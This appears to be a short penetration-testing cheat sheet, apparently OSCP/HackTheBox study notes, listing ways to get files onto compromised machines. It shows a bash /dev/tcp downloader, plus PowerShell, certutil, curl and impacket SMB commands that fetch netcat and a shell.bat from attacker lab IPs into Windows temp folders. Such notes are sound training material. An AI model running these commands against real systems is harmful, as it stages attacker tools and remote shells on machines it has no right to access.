# Check `curl`, `python`, `ssh`, `netcat` for linux
* https://github.com/A1vinSmith/OSCP-PWK/wiki/Netcat
### If nothing there
https://unix.stackexchange.com/questions/83926/how-to-download-a-file-using-just-bash-and-nothing-else-no-curl-wget-perl-et

```
function __curl() {
  read proto server path <<<$(echo ${1//// })
  DOC=/${path// //}
  HOST=${server//:*}
  PORT=${server//*:}
  [[ x"${HOST}" == x"${PORT}" ]] && PORT=80

  exec 3<>/dev/tcp/${HOST}/$PORT
  echo -en "GET ${DOC} HTTP/1.0\r\nHost: ${HOST}\r\n\r\n" >&3
  (while read line; do
   [[ "$line" == $'\r' ]] && break
  done && cat) <&3
  exec 3>&-
}

__curl http://www.google.com/favicon.ico > mine.ico
```

# Windows
### Powershell
Checking more from the "Hacker-tools" plugin
```cmd
powershell IWR http://10.10.16.9/shell.bat -OutFile shell.bat

powershell -c wget http://10.10.16.12/nc.exe -outfile c:\\windows\\temp\\nc.exe
```

### SMB
```
python3 /usr/share/doc/python3-impacket/examples/smbserver.py kali .
copy \\10.10.16.9\kali\nc.exe nc.exe
```

### certutil 
```cmd
certutil -urlcache -f http://10.10.16.9/nc.exe nc.exe
```

### curl
```cmd
curl 10.10.16.12/nc64.exe -o c:\\windows\\temp\\nc64.exe
```

### HTB Academy Module

### Others
* https://isroot.nl/2018/07/09/post-exploitation-file-transfers-on-windows-the-manual-way/